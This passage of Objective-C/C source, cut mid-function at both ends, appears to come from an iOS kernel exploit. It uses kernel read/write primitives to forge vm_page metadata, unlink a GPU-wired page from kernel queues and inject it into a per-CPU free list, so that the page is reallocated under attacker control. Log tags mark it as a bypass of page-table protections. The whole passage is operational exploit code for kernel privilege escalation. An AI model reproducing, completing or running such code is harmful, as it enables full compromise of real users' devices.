        gUPTInjBSlot0Before = slot0B;
        gUPTInjBHeadBefore = headB;
        gUPTInjBX9 = x9W;
        gUPTInjBWorkerCpu = cpuWorker2;
        gUPTInjBMainCpu = cpuMain;
        freeHeadAddr = x9W + 8ULL;
        finalOk = YES;
        break;
    }
    if (!finalOk) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BOOL restored = UPTRestoreSyntheticMeta(metaVA, before, desired);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=final_validation mainCpu=%u workerCpu=%u slot0=0x%llx head=0x%llx meta=0x%llx restored=%d",
            cpuMain, cpuWorker, slot0B, headB, metaVA,
            restored ? 1 : 0]);
        return NO;
    }
    gUPTInjFinalCheckNs = NowNs();

    // Publish on the parked CPU's free-list head, then wake the parked
    // helper back-to-back.  No logging or reads between the publish and the
    // wake; the publishing CPU's own allocations cannot touch the parked
    // CPU's head.
    int kres = krw_kmax64_quiet(freeHeadAddr, metaVA);
    if (kres == KRWStatusOK) {
        __atomic_store_n(&ws->go, 1, __ATOMIC_RELEASE);
    }
    gUPTInjPublishDoneNs = NowNs();
    if (kres != KRWStatusOK) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BOOL restored = UPTRestoreSyntheticMeta(metaVA, before, desired);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_PUBLISH_FAIL addr=0x%llx meta=0x%llx kres=%d restored=%d",
            freeHeadAddr, metaVA, kres, restored ? 1 : 0]);
        return NO;
    }
    uint64_t fwStart = gUPTInjPublishDoneNs;
    while (!__atomic_load_n(&ws->faultDone, __ATOMIC_ACQUIRE) &&
           (NowNs() - fwStart) < 500000000ULL) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    BOOL faulted = __atomic_load_n(&ws->faultDone, __ATOMIC_ACQUIRE) != 0;
    gUPTInjFaultDoneNs = NowNs();
    __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
    pthread_join(wthread, NULL);

    if (!faulted) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=fault_timeout meta=0x%llx headAddr=0x%llx",
            metaVA, freeHeadAddr]);
        return NO;
    }

    gUPTInjX9Addr = x9W;
    gUPTInjFreeHeadAddr = freeHeadAddr;
    gUPTInjMetaVA = metaVA;
    if (outMetaVA) *outMetaVA = metaVA;
    if (outFreeHeadAddr) *outFreeHeadAddr = freeHeadAddr;
    return YES;
}

typedef struct {
    pthread_t thread;
    uint64_t kthread;
    BOOL started;
} UPTFaultWorkerHandle;

static void UPTStopFaultWorker(UPTFaultWorkerHandle *wh) {
    if (!wh || !wh->started) return;
    __atomic_store_n(&gUPTFaultWorker.stop, 1, __ATOMIC_RELEASE);
    pthread_join(wh->thread, NULL);
    wh->started = NO;
}

static BOOL UPTStartFaultWorker(uint64_t faultVA, UPTFaultWorkerHandle *wh) {
    if (!wh || !faultVA) return NO;
    memset(wh, 0, sizeof(*wh));
    UPTFaultWorkerState *ws = &gUPTFaultWorker;
    ws->ready = 0; ws->go = 0; ws->stop = 0; ws->setupOk = 0;
    ws->faultDone = 0; ws->armRT = 0; ws->rtReady = 0;
    ws->rtArmed = 0; ws->rtKr = 0; ws->rtRevertKr = 0;
    ws->scrub = 0; ws->scrubDone = 0; ws->scrubOk = 0;
    ws->scrubBase = NULL; ws->scrubSize = 0;
    ws->rtComp = 0; ws->thread = 0; ws->faultVA = faultVA;
    __sync_synchronize();
    gUPTInjWarmStartNs = NowNs();
    int perr = pthread_create(&wh->thread, NULL, UPTFaultWorkerEntry, ws);
    if (perr != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=worker_spawn err=%d", perr]);
        return NO;
    }
    wh->started = YES;
    uint64_t spawnStart = NowNs();
    while (!__atomic_load_n(&ws->ready, __ATOMIC_ACQUIRE) &&
           (NowNs() - spawnStart) < 5000000000ULL) {
        usleep(1000);
    }
    if (!__atomic_load_n(&ws->ready, __ATOMIC_ACQUIRE) ||
        !__atomic_load_n(&ws->setupOk, __ATOMIC_ACQUIRE) ||
        !ws->thread) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=worker_setup ready=%d ok=%d thread=0x%llx",
            (int)ws->ready, (int)ws->setupOk,
            (unsigned long long)ws->thread]);
        UPTStopFaultWorker(wh);
        return NO;
    }
    wh->kthread = ws->thread;
    gUPTInjWarmDoneNs = NowNs();
    return YES;
}

// Wait for the target to be wired, snapshot it, then drop its CPU mapping
// (and SPTM frame reference) while the Metal buffer keeps the page resident,
// wired and GPU-mapped.  All slow reads/animation happen before the long GPU
// shader is committed.
static BOOL UPTPrepareInjectTarget(UPTEnv *env, int b, int k,
                                   uint64_t *outMetaVA,
                                   uint64_t before[8],
                                   uint64_t desired[8]) {
    if (outMetaVA) *outMetaVA = 0;
    if (!env || !gVM.valid || b < 0 || b >= env->nbuf ||
        k < 0 || k >= UPT_NPAGES || !before || !desired) return NO;
    UPTBuf *bb = &env->bufs[b];
    if (!bb->havePT[k] || !bb->managed[k] || !bb->base) return NO;
    uint64_t pa = bb->pa[k];
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum ||
        (uint64_t)(pnum - gVM.firstPnum) >= (uint64_t)gVM.count) return NO;
    uint64_t metaVA = gVM.pagesPtr +
        (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL;
    if (!UPTMetaPtrOk(metaVA)) return NO;

    memset(before, 0, 8 * sizeof(uint64_t));
    uint16_t wire = 0;
    uint8_t qs = 0;
    BOOL wired = NO;
    for (int tries = 0; tries < 500; ++tries) {
        if (!KReadBytes(metaVA, before, 8 * sizeof(uint64_t))) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_META_READ_FAIL meta=0x%llx", metaVA]);
            return NO;
        }
        wire = 0;
        memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
        qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
        if (wire > 0 && (qs == 14 || qs == 1)) {
            wired = YES;
            break;
        }
        usleep(1000);
    }
    BOOL canonical = (before[5] & 0x00800000ULL) != 0;
    if (!wired || !canonical || before[0] != 0 || before[1] != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=target_state wired=%d qs=%u wire=%u canon=%d q0=0x%llx q1=0x%llx",
            wired ? 1 : 0, qs, wire, canonical ? 1 : 0, before[0],
            before[1]]);
        return NO;
    }
    memcpy(desired, before, 8 * sizeof(uint64_t));
    desired[0] = 0;
    desired[3] = 0;
    desired[4] = 0;
    desired[5] = 0x0000000000800000ULL;

    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_PRE pa=0x%llx meta=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx wire=%u qs=%u canon=%d desired3=0x%llx desired4=0x%llx desired5=0x%llx",
        pa, metaVA, before[0], before[1], before[2], before[3],
        before[4], before[5], wire, qs, canonical ? 1 : 0,
        desired[3], desired[4], desired[5]]);

    uint64_t targetVA = (uint64_t)(bb->base +
        (size_t)k * (size_t)env->pageSize);
    BypassPteWalk upre = WalkUserVA(targetVA);
    if (!upre.ok || upre.pa != pa) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=stale_target_va va=0x%llx pa=0x%llx walkOk=%d walkPA=0x%llx",
            targetVA, pa, upre.ok ? 1 : 0, upre.ok ? upre.pa : 0]);
        return NO;
    }
    uint64_t preCanary = 0;
    if (!KReadU64(upre.alias, &preCanary) || preCanary != bb->canary[k]) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=canary_changed va=0x%llx pa=0x%llx canary=0x%llx expect=0x%llx",
            targetVA, pa, preCanary, bb->canary[k]]);
        return NO;
    }
    errno = 0;
    int urc = munmap((void *)(uintptr_t)targetVA, env->pageSize);
    int uerr = errno;
    BypassPteWalk upost = WalkUserVA(targetVA);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_UNMAP va=0x%llx rc=%d errno=%d preOk=%d preLeaf=0x%llx prePA=0x%llx postOk=%d postPA=0x%llx",
        targetVA, urc, uerr, upre.ok ? 1 : 0, upre.ok ? upre.leaf : 0,
        upre.ok ? upre.pa : 0, upost.ok ? 1 : 0, upost.ok ? upost.pa : 0]);
    if (urc != 0 || (upost.ok && upost.pa == pa)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=cpu_unmap_failed va=0x%llx rc=%d errno=%d",
            targetVA, urc, uerr]);
        return NO;
    }

    // Re-snapshot after the CPU mapping is gone; the page must still be
    // wired, canonical and clean enough for the synthetic free-page template.
    if (!KReadBytes(metaVA, before, 8 * sizeof(uint64_t))) {
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=post_unmap_meta_read");
        return NO;
    }
    wire = 0;
    memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
    qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
    canonical = (before[5] & 0x00800000ULL) != 0;
    if (!(wire > 0 && (qs == 14 || qs == 1)) || !canonical ||
        before[0] != 0 || before[1] != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=post_unmap_target_state wired=%d qs=%u wire=%u canon=%d q0=0x%llx q1=0x%llx",
            (wire > 0 && (qs == 14 || qs == 1)) ? 1 : 0, qs, wire,
            canonical ? 1 : 0, before[0], before[1]]);
        return NO;
    }
    memcpy(desired, before, 8 * sizeof(uint64_t));
    desired[0] = 0;
    desired[3] = 0;
    desired[4] = 0;
    desired[5] = 0x0000000000800000ULL;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_POST_SNAPSHOT meta=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx wire=%u qs=%u canon=%d",
        metaVA, before[0], before[1], before[2], before[3],
        before[4], before[5], wire, qs, canonical ? 1 : 0]);
    if (outMetaVA) *outMetaVA = metaVA;
    return YES;
}

// Fast post-keeper path: the target VA/mapping/canary and clean metadata were
// already validated before the GPU keeper was committed.  While the keeper is
// live we only re-read live metadata, drop the CPU mapping, and re-read the
// page metadata once to prove the GPU wire kept it alive.  This keeps the
// post-commit window well below the IOGPU command-buffer hang watchdog.
static BOOL UPTPrepareInjectTargetFast(UPTEnv *env, int b, int k,
                                       uint64_t *outMetaVA,
                                       uint64_t before[8],
                                       uint64_t desired[8]) {
    if (outMetaVA) *outMetaVA = 0;
    if (!env || !gVM.valid || b < 0 || b >= env->nbuf ||
        k < 0 || k >= UPT_NPAGES || !before || !desired) return NO;
    UPTBuf *bb = &env->bufs[b];
    if (!bb->havePT[k] || !bb->managed[k] || !bb->base) return NO;
    uint64_t pa = bb->pa[k];
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum ||
        (uint64_t)(pnum - gVM.firstPnum) >= (uint64_t)gVM.count) return NO;
    uint64_t metaVA = gVM.pagesPtr +
        (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL;
    if (!UPTMetaPtrOk(metaVA)) return NO;

    if (!KReadBytes(metaVA, before, 8 * sizeof(uint64_t))) {
        BypassLog(@"BYPASS UPT FREEINJ_META_READ_FAIL meta=pre");
        return NO;
    }
    uint16_t wire = 0;
    memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
    uint8_t qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
    uint8_t sp = (uint8_t)((before[5] >> 20) & 0x03ULL);
    BOOL canonical = (before[5] & 0x00800000ULL) != 0;
    BOOL idlePage = (wire == 0 && (qs == 10 || qs == 11 || qs == 12) &&
        before[1] == 0 && sp == 0);
    BOOL hasObj = (before[3] >> 32) != 0 && before[4] != ~0ULL &&
        before[2] != 0;
    BOOL wiredPage = (wire > 0 && qs == 14 && before[0] == 0 &&
        before[1] == 0);
    BOOL stateOk = gUPTIdleGpuInject ? (idlePage && hasObj) : wiredPage;
    if (!stateOk || !canonical) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=fast_pre_state idle=%d page=%d hasObj=%d qs=%u wire=%u canon=%d q0=0x%llx q1=0x%llx q3=0x%llx q4=0x%llx",
            idlePage ? 1 : 0, stateOk ? 1 : 0, hasObj ? 1 : 0, qs, wire,
            canonical ? 1 : 0, before[0], before[1], before[3],
            before[4]]);
        return NO;
    }
    memset(desired, 0, 8 * sizeof(uint64_t));
    desired[4] = ~0ULL;
    desired[5] = 0x0000000100800000ULL;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_PRE pa=0x%llx meta=0x%llx idle=%d q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx wire=%u qs=%u canon=%d desired3=0x%llx desired4=0x%llx desired5=0x%llx",
        pa, metaVA, gUPTIdleGpuInject ? 1 : 0, before[0], before[1],
        before[2], before[3], before[4], before[5], wire, qs,
        canonical ? 1 : 0, desired[3], desired[4], desired[5]]);

    uint64_t targetVA = (uint64_t)(bb->base +
        (size_t)k * (size_t)env->pageSize);
    errno = 0;
    int urc = munmap((void *)(uintptr_t)targetVA, env->pageSize);
    int uerr = errno;
    if (urc != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNMAP va=0x%llx rc=%d errno=%d preOk=1 preLeaf=0x0 prePA=0x%llx postOk=0 postPA=0x0",
            targetVA, urc, uerr, pa]);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=cpu_unmap_failed va=0x%llx rc=%d errno=%d",
            targetVA, urc, uerr]);
        return NO;
    }
    if (!KReadBytes(metaVA, before, 8 * sizeof(uint64_t))) {
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=post_unmap_meta_read");
        return NO;
    }
    wire = 0;
    memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
    qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
    sp = (uint8_t)((before[5] >> 20) & 0x03ULL);
    canonical = (before[5] & 0x00800000ULL) != 0;
    idlePage = (wire == 0 && (qs == 10 || qs == 11 || qs == 12) &&
        before[1] == 0 && sp == 0);
    hasObj = (before[3] >> 32) != 0 && before[4] != ~0ULL &&
        before[2] != 0;
    uint64_t canaryNow = 0;
    BOOL canaryOk = KReadU64(bb->alias[k], &canaryNow) &&
        canaryNow == bb->canary[k];
    wiredPage = (wire > 0 && qs == 14 && before[0] == 0 &&
        before[1] == 0);
    stateOk = gUPTIdleGpuInject ? (idlePage && hasObj && canaryOk) :
        wiredPage;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_UNMAP va=0x%llx rc=%d errno=%d preOk=1 preLeaf=0x0 prePA=0x%llx postOk=%d postPA=0x0 canaryOk=%d",
        targetVA, urc, uerr, pa, stateOk ? 1 : 0, canaryOk ? 1 : 0]);
    if (!stateOk || !canonical) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=post_unmap_target_state idle=%d page=%d hasObj=%d canary=%d qs=%u wire=%u canon=%d q0=0x%llx q1=0x%llx q3=0x%llx q4=0x%llx",
            idlePage ? 1 : 0, stateOk ? 1 : 0, hasObj ? 1 : 0,
            canaryOk ? 1 : 0, qs, wire, canonical ? 1 : 0,
            before[0], before[1], before[3], before[4]]);
        return NO;
    }
    memset(desired, 0, 8 * sizeof(uint64_t));
    desired[4] = ~0ULL;
    desired[5] = 0x0000000100800000ULL;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_POST_SNAPSHOT meta=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx wire=%u qs=%u canon=%d idle=%d desired4=0x%llx desired5=0x%llx",
        metaVA, before[0], before[1], before[2], before[3],
        before[4], before[5], wire, qs, canonical ? 1 : 0,
        gUPTIdleGpuInject ? 1 : 0, desired[4], desired[5]]);
    if (outMetaVA) *outMetaVA = metaVA;
    return YES;
}

// Metadata writes, final CPU/magazine validation, publication and wake,
// with the worker already parked and the GPU gate already scheduled.
static BOOL UPTInjectPreparedWorker(UPTEnv *env, int b, int k,
                                    uint64_t faultVA,
                                    uint64_t mainThread,
                                    UPTFaultWorkerHandle *wh,
                                    uint64_t metaVA,
                                    uint64_t before[8],
                                    uint64_t desired[8],
                                    uint64_t *outMetaVA,
                                    uint64_t *outFreeHeadAddr) {
    if (outMetaVA) *outMetaVA = 0;
    if (outFreeHeadAddr) *outFreeHeadAddr = 0;
    if (!env || !wh || !wh->started || !wh->kthread || !mainThread ||
        !metaVA || !UPTMetaPtrOk(metaVA)) return NO;
    UPTFaultWorkerState *ws = &gUPTFaultWorker;
    BOOL targetUnlinked = NO;

    // Start the GPU writer before arming the helper's RT policy.  In
    // target-only mode the shader continuously stores marker/self PTEs at
    // leaf entries 2047/2046 while the page is still data and across the
    // bzero/retype window, so an in-flight store can land after retype.
    if (!env->sprayParams && !gUPTIdleGpuInject) {
        UPTStopFaultWorker(wh);
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=no_spray_params");
        return NO;
    }
    if (gUPTIdleGpuInject) {
        BypassLog(@"BYPASS UPT FREEINJ_GPU_GO mode=idle_then_blit");
    } else {
        UPTSprayParams *sp = (UPTSprayParams *)env->sprayParams.contents;
        sp->go = 1;
        __sync_synchronize();
        BypassLog(@"BYPASS UPT FREEINJ_GPU_GO mode=loop");
    }

    // Arm the helper with a real-time policy so it cannot be preempted off
    // its CPU between final validation and the fault that pops the target.
    // Do NOT use preemption_count here: pmap_page_alloc() rejects allocation
    // when pmap_is_preemptible() is false.
    uint64_t armStart = NowNs();
    __atomic_store_n(&ws->armRT, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&ws->rtReady, __ATOMIC_ACQUIRE) &&
           (NowNs() - armStart) < 2000000000ULL) {
        usleep(500);
    }
    gUPTInjArmUs = (NowNs() - armStart) / 1000ULL;
    gUPTInjRtKr = ws->rtKr;
    gUPTInjRtComp = ws->rtComp;
    if (!__atomic_load_n(&ws->rtReady, __ATOMIC_ACQUIRE) ||
        ws->rtKr != KERN_SUCCESS) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=rt_policy rtReady=%d rtKr=%d comp=%llu arm_us=%llu",
            (int)ws->rtReady, (int)ws->rtKr,
            (unsigned long long)ws->rtComp,
            (unsigned long long)gUPTInjArmUs]);
        return NO;
    }

    // Final validation immediately before scrubbing/publication.  Re-read
    // the helper's CPU and its free-page magazine while the helper is parked
    // on that CPU.  The head must be either empty or a real vm_page metadata
    // pointer from the vm_pages array; never publish over an already corrupt
    // magazine.
    uint64_t mainPacked = 0, mainCpud = 0, mainX9 = 0;
    uint64_t wPacked = 0, wCpud = 0, x9W = 0;
    uint32_t cpuMain = 0, cpuWorker = 0;
    uint64_t slot0B = 0, headB = 0;
    BOOL finalOk = NO, headOk = NO;
    uint64_t freeHeadAddr = 0;
    int finalAttempts = 0;
    int finalFail = 0;
    BOOL lastPtrOk = NO, lastAligned = NO, lastNeq = NO;
    // The subtype-9 zero carrier can leave a small parser residue instead
    // of an exact zero.  If the idle target's q0 (NEXT_PAGE) was nonzero we
    // splice it in front of the existing valid magazine head: q0 = headB.
    // _vm_page_list_pop() then moves headB back into the per-CPU head and
    // zeroes the popped page's q0 itself before vm_page_grab_finalize().
    BOOL needSplice = (before[0] != 0);
    for (int attempt = 0; attempt < 16; ++attempt) {
        finalAttempts = attempt + 1;
        if (!UPTReadThreadPC(wh->kthread, &wPacked, &wCpud, &x9W)) {
            finalFail = 1;
            usleep(200);
            continue;
        }
        cpuWorker = (uint32_t)(wPacked & 0xffffULL);
        uint64_t fq2[2] = {0, 0};
        if (!KReadBytes(x9W, fq2, 16)) {
            finalFail = 2;
            usleep(200);
            continue;
        }
        slot0B = fq2[0];
        headB = fq2[1];
        if (!UPTReadThreadPC(mainThread, &mainPacked, &mainCpud, &mainX9)) {
            finalFail = 3;
            usleep(200);
            continue;
        }
        cpuMain = (uint32_t)(mainPacked & 0xffffULL);
        if (cpuMain == cpuWorker) {
            finalFail = 4;
            usleep(200);
            continue;
        }
        uint64_t wPacked2 = 0, wCpud2 = 0, x9W2 = 0;
        if (!UPTReadThreadPC(wh->kthread, &wPacked2, &wCpud2, &x9W2)) {
            finalFail = 5;
            usleep(200);
            continue;
        }
        uint32_t cpuWorker2 = (uint32_t)(wPacked2 & 0xffffULL);
        if (x9W2 != x9W || cpuWorker2 != cpuWorker ||
            cpuWorker2 == cpuMain) {
            finalFail = 6;
            usleep(200);
            continue;
        }
        gUPTInjBSlot0Before = slot0B;
        gUPTInjBHeadBefore = headB;
        gUPTInjBX9 = x9W;
        gUPTInjBWorkerCpu = cpuWorker2;
        gUPTInjBMainCpu = cpuMain;
        freeHeadAddr = x9W + 8ULL;
        lastPtrOk = UPTMetaPtrOk(headB);
        lastAligned = (headB & 0x3fULL) == 0;
        lastNeq = headB != metaVA;
        headOk = needSplice ?
            (headB != 0 && lastPtrOk && lastAligned && lastNeq) :
            (headB == 0 || (lastPtrOk && lastAligned && lastNeq));
        if (!headOk) {
            finalFail = 7;
            usleep(200);
            continue;
        }
        finalOk = YES;
        break;
    }
    if (!finalOk || !headOk) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=final_validation mainCpu=%u workerCpu=%u slot0=0x%llx head=0x%llx headOk=%d splice=%d meta=0x%llx finalOk=%d attempts=%d fail=%d ptrOk=%d aligned=%d neq=%d pages=0x%llx end=0x%llx",
            cpuMain, cpuWorker, slot0B, headB, headOk ? 1 : 0,
            needSplice ? 1 : 0, metaVA, finalOk ? 1 : 0, finalAttempts,
            finalFail, lastPtrOk ? 1 : 0, lastAligned ? 1 : 0,
            lastNeq ? 1 : 0, gVM.pagesPtr, gVM.pagesEnd]);
        return NO;
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_FINAL mainCpu=%u workerCpu=%u slot0=0x%llx head=0x%llx splice=%d freeHeadAddr=0x%llx meta=0x%llx",
        cpuMain, cpuWorker, slot0B, headB, needSplice ? 1 : 0,
        freeHeadAddr, metaVA]);

    // Evict any stale/dirty cache lines on the helper CPU before the ANE
    // writes.  Without this, a per-CPU free_pages line cached on the worker
    // core can make vm_page_grab_options() read an old head even though the
    // main CPU's observed write verified the new value.
    if (!gUPTFaultWorker.scrubOk || gUPTFaultWorker.scrubSize < 1024) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=scrub_unavailable");
        return NO;
    }
    uint64_t scrubStart = NowNs();
    __atomic_store_n(&ws->scrub, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&ws->scrubDone, __ATOMIC_ACQUIRE) &&
           (NowNs() - scrubStart) < 2000000000ULL) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    BOOL scrubbed = __atomic_load_n(&ws->scrubDone, __ATOMIC_ACQUIRE) != 0;
    if (!scrubbed) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=scrub_timeout size=%llu",
            (unsigned long long)ws->scrubSize]);
        return NO;
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_SCRUB ok=1 size=%llu elapsed_us=%llu",
        (unsigned long long)ws->scrubSize,
        (unsigned long long)((NowNs() - scrubStart) / 1000ULL)]);

    // The worker's dirty write-back may have restored the old magazine head
    // during the scrub, and the helper may have migrated while scrubbing.
    // Re-resolve its current CPU and validate that CPU's magazine.  A stale
    // x9W here would poison one CPU while the helper faults on another.
    uint64_t fqPost[2] = {0, 0};
    BOOL postStable = NO;
    uint32_t lastPostWorkerCpu = 0, lastPostMainCpu = 0;
    uint64_t lastPostHead = 0, lastPostSlot0 = 0;
    for (int attempt = 0; attempt < 16; ++attempt) {
        uint64_t wp = 0, wc = 0, wx = 0;
        uint64_t mp = 0, mc = 0, mx = 0;
        uint64_t wp2 = 0, wc2 = 0, wx2 = 0;
        if (!UPTReadThreadPC(wh->kthread, &wp, &wc, &wx)) break;
        uint32_t cw = (uint32_t)(wp & 0xffffULL);
        uint64_t fqNow[2] = {0, 0};
        if (!KReadBytes(wx, fqNow, 16)) break;
        if (!UPTReadThreadPC(mainThread, &mp, &mc, &mx)) break;
        uint32_t cm = (uint32_t)(mp & 0xffffULL);
        if (!UPTReadThreadPC(wh->kthread, &wp2, &wc2, &wx2)) break;
        uint32_t cw2 = (uint32_t)(wp2 & 0xffffULL);
        lastPostWorkerCpu = cw2;
        lastPostMainCpu = cm;
        lastPostHead = fqNow[1];
        lastPostSlot0 = fqNow[0];
        if (wx2 != wx || cw2 != cw || cw2 == cm) {
            usleep(200);
            continue;
        }
        BOOL hOk = needSplice ?
            (fqNow[1] != 0 && UPTMetaPtrOk(fqNow[1]) &&
             (fqNow[1] & 0x3fULL) == 0 && fqNow[1] != metaVA) :
            (fqNow[1] == 0 || (UPTMetaPtrOk(fqNow[1]) &&
             (fqNow[1] & 0x3fULL) == 0 && fqNow[1] != metaVA));
        if (!hOk) {
            usleep(200);
            continue;
        }
        x9W = wx;
        cpuWorker = cw2;
        cpuMain = cm;
        fqPost[0] = fqNow[0];
        fqPost[1] = fqNow[1];
        postStable = YES;
        break;
    }
    if (!postStable) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=post_scrub_head workerCpu=%u mainCpu=%u slot0=0x%llx head=0x%llx splice=%d meta=0x%llx",
            lastPostWorkerCpu, lastPostMainCpu, lastPostSlot0,
            lastPostHead, needSplice ? 1 : 0, metaVA]);
        return NO;
    }
    slot0B = fqPost[0];
    headB = fqPost[1];
    freeHeadAddr = x9W + 8ULL;
    gUPTInjBSlot0Before = slot0B;
    gUPTInjBHeadBefore = headB;
    gUPTInjBX9 = x9W;
    gUPTInjBWorkerCpu = cpuWorker;
    gUPTInjBMainCpu = cpuMain;
    headOk = YES;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_SCRUB_HEAD workerCpu=%u mainCpu=%u slot0=0x%llx head=0x%llx headOk=%d splice=%d meta=0x%llx",
        cpuWorker, cpuMain, slot0B, headB, headOk ? 1 : 0,
        needSplice ? 1 : 0, metaVA]);
    if (headB != 0 && metaVA <= headB) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=head_order workerCpu=%u head=0x%llx meta=0x%llx needMetaAboveHead=1",
            cpuWorker, headB, metaVA]);
        return NO;
    }

    // Do not leave the recycled page reachable from its old page queue,
    // object memq chain, or hash bucket.  v198 panicked in pageout because
    // the inactive queue still led to this page after vmp_object was cleared.
    uint64_t unlinkMeta[8] = {0};
    if (!KReadBytes(metaVA, unlinkMeta, sizeof(unlinkMeta))) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=read_fail");
        return NO;
    }
    if (!UPTUnlinkIdleTarget(metaVA, unlinkMeta)) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=unlink_fail meta=0x%llx",
            metaVA]);
        return NO;
    }
    targetUnlinked = YES;

    // Critical section: synthesize the target's vm_page metadata AFTER the
    // worker scrub, so no dirty copy of these lines can be written back over
    // our synthetic metadata.  The target has now been detached from its old
    // page queue/object/hash links.
    uint64_t finalDesired[8] = {0};
    memcpy(finalDesired, desired, sizeof(finalDesired));
    if (needSplice) {
        finalDesired[0] = headB;
    }
    gUPTInjPrepStartNs = NowNs();
    gUPTInjCritStartNs = gUPTInjPrepStartNs;
    BOOL mok = YES;
    for (int qi = 0; qi < 6 && mok; ++qi) {
        if (before[qi] == finalDesired[qi]) continue;
        if (krw_kwrite64_synth_quiet(metaVA + (uint64_t)qi * 8ULL,
                                     finalDesired[qi]) != KRWStatusOK) {
            mok = NO;
        }
    }
    gUPTInjReadDoneNs = NowNs();
    if (!mok) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BOOL restored = targetUnlinked ? NO : UPTRestoreSyntheticMeta(metaVA,
            before, finalDesired);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_META_WRITE_FAIL meta=0x%llx restored=%d unlinked=%d",
            metaVA, restored ? 1 : 0, targetUnlinked ? 1 : 0]);
        return NO;
    }

    // Verify the fields the allocator actually reads.  q0 is either the
    // validated old head (when spliced) or zero; q1 must be zero; q3's
